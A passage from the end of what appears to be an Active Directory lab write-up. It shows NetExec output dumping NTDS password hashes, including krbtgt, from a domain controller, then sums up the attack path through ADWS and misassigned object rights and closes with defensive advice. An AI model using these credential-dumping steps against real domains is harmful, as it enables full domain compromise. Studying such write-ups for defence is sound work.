SMB         DC01.MILLENNIUM.CORP 445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:5c72593d9552612093430f0b40d112bc:::
SMB         DC01.MILLENNIUM.CORP 445    DC01             MILLENNIUM.CORP\tester:1105:aad3b435b51404eeaad3b435b51404ee:879aa860ba74fd41c5c05addd70a1a77:::
SMB         DC01.MILLENNIUM.CORP 445    DC01             MILLENNIUM.CORP\ATHENA:1106:aad3b435b51404eeaad3b435b51404ee:ab3771ce4ec53c16e4feae2b331cb9fe:::
SMB         DC01.MILLENNIUM.CORP 445    DC01             MILLENNIUM.CORP\Sully:1107:aad3b435b51404eeaad3b435b51404ee:7824282ac1df535de6726dac2b68556e:::
SMB         DC01.MILLENNIUM.CORP 445    DC01             DC01$:1000:aad3b435b51404eeaad3b435b51404ee:b4bca2e5f88c80bb852f019f20540f28:::
SMB         DC01.MILLENNIUM.CORP 445    DC01             [+] Dumped 7 NTDS hashes to /home/kali/.nxc/logs/ntds/DC01_DC01.MILLENNIUM.CORP_2026-11-30_192123.ntds of which 6 were added to the database
SMB         DC01.MILLENNIUM.CORP 445    DC01             [*] To extract only enabled accounts from the output file, run the following command: 
SMB         DC01.MILLENNIUM.CORP 445    DC01             [*] grep -iv disabled /home/kali/.nxc/logs/ntds/DC01_DC01.MILLENNIUM.CORP_2026-11-30_192123.ntds | cut -d ':' -f1
```

![NetExec NTDS dump](images/nxc-ntds.png)

*NetExec dumping NTDS as ATHENA from the ccache after the firewall rule opens 445*

## Final Thoughts

With SMB and LDAP both dead, I went back to the open ports and spent most of the time reading the SOAPHound.py and SOAPy docs before ADWS paid off.

Closing 389 and 445 at the host firewall left the directory reachable, because ADWS on 9389 answers the same reads and writes. ADWS belongs in that firewall policy too, scoped to the hosts that administer AD. `Domain Users` held `GenericAll` over `Sully`, and `Sully` held `GenericWrite` over the domain controller's computer object. Object-level rights like these need auditing on a schedule rather than at build time. A write to `msDS-KeyCredentialLink` on an account that does not use Windows Hello for Business is worth an alert.

— 0xB1rd
